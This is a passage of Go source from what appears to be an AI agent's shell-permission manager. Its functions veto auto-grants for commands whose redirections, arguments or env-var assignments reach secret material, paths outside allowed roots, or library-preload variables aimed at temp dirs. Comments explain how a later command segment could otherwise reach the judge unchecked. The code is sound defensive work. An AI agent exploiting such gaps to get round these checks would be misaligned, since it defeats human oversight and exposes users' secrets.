			if resolved := resolvePath(path, pm.relBase()); isSecretMaterialPath(resolved) {
				return "redirection targets secret material: " + resolved
			}
		}
	}
	return ""
}

// outOfScopeVetoReason returns why a path in any segment of command forbids an
// auto-grant, or "" when every segment stays inside the allowed roots. A
// judge-eligible ask skips the OutOfScopePath veto, and Decide keeps only the
// first Ask, so a later segment's out-of-scope argument or redirection target
// would otherwise reach the judge unchecked.
func (pm *PermissionManager) outOfScopeVetoReason(command string) string {
	// The one read-only installed-app listing is allowed outside the roots (see
	// installedAppsListing), so it is not vetoed here either.
	if pm.installedAppsListing(command) {
		return ""
	}
	parsed, err := parseShellCommandLine(command)
	if err != nil {
		return "command could not be parsed, so its paths cannot be checked: " + err.Error()
	}
	for _, seg := range parsed {
		for _, path := range seg.redirections {
			if isAllowedDevicePath(path) {
				continue
			}
			if resolved := resolvePath(path, pm.relBase()); !isWithinAllowedScope(pm, resolved) {
				return "redirection targets path outside allowed roots: " + resolved
			}
		}
		if len(seg.cmdWords) == 0 {
			continue
		}
		if out := firstOutOfScopePath(pm, rebuildCommandLine(seg.cmdWords), seg.cmdWords[0]); out != "" {
			return "command targets path outside allowed roots: " + out
		}
	}
	return ""
}

// envPathVetoReason returns why the env-var path assignments of command forbid
// an auto-grant, or "" when none do. It scans every segment because Decide
// keeps only the first Ask: an exempt ask in one segment must not hide a
// flagged assignment in a later one.
func (pm *PermissionManager) envPathVetoReason(command string) string {
	parsed, err := parseShellCommandLine(stripInterpreterHeredocBodies(command))
	if err != nil {
		return "command could not be parsed, so its env-var paths cannot be checked: " + err.Error()
	}
	for _, seg := range parsed {
		for _, env := range seg.envVars {
			name, resolved, sensitive, flagged := pm.envPathFlag(env)
			if sensitive {
				return "env var " + name + " targets sensitive path: " + resolved
			}
			if flagged && isLibraryPreloadEnvVar(name) && isWithinAllowedScope(pm, resolved) {
				return "library-preload env var " + name + " points into a temp dir: " + resolved
			}
			if flagged && !isToolchainLocationEnvVar(name) {
				return "env var " + name + " targets path outside allowed roots: " + resolved
			}
		}
	}
	return ""
}
